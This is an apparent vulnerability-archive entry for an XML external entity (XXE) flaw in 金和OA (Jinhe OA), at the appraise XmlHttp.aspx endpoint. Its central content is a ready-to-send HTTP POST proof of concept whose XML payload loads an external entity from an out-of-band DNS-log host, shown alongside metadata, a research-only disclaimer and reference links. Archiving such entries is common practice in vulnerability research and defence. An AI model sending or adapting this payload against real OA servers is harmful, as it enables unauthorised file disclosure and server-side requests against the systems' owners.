---
title: 金和OA appraise-XmlHttp XXE漏洞
cve: ''
severity: 高危
type: XML 外部实体注入
vendor: 金和
product: 金和OA
published: '2025-11-06'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1986260559208779776
biupoc_url: https://poc.biu.life/ti/5JBo4nCJAcVjisZzn-ax-bPzvTv6p_TNcduGqQv5B8QqNh6pW8zi1OQJ9YNRMuCUvdhQsmcl1J5CNY5S
references:
- https://mrxn.net/jswz/jhsoft-appraise-XmlHttp-xxe-sqli.html
- https://cn-sec.com/archives/4652188.html
- https://xvi.vulbox.com/detail/1986260559208779776
- https://mrxn.net/jswz/jhsoft-ExcerptAppraiseSet-xxe.html
- https://buaq.net/go-374094.html
---

# 金和OA appraise-XmlHttp XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5JBo4nCJAcVjisZzn-ax-bPzvTv6p_TNcduGqQv5B8QqNh6pW8zi1OQJ9YNRMuCUvdhQsmcl1J5CNY5S) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML 外部实体注入
- **影响产品**：金和OA
- **收录日期**：2025-11-06
- **PoC 状态**：Public

## 描述

金和OA appraise-XmlHttp XXE漏洞

## PoC

```http
POST /c6/Jhsoft.Web.appraise/XmlHttp.aspx/ HTTP/1.1
Host: 
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY % remote SYSTEM "http://xxe.dnslog.pt/xxe_test">
%remote;]>
<root/>
```

独立文件：[`pocs/2025/2025_金和oa-appraise-xmlhttp-xxe漏洞.http`](../../pocs/2025/2025_金和oa-appraise-xmlhttp-xxe漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1986260559208779776
- https://mrxn.net/jswz/jhsoft-appraise-XmlHttp-xxe-sqli.html
- https://cn-sec.com/archives/4652188.html
- https://xvi.vulbox.com/detail/1986260559208779776
- https://mrxn.net/jswz/jhsoft-ExcerptAppraiseSet-xxe.html
- https://buaq.net/go-374094.html
